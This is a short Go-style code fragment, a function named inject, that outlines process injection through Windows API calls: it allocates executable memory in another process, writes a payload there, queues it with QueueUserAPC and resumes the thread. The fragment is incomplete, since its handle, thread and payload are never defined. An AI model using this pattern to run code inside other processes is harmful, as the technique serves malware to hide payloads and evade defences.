package example
const CREATE_SUSPENDED = 4
func inject() {
 p := VirtualAllocEx(handle, 0, 4096, 0x3000, 0x40)
 WriteProcessMemory(handle, p, payload)
 QueueUserAPC(p, thread, 0)
 ResumeThread(thread)
}
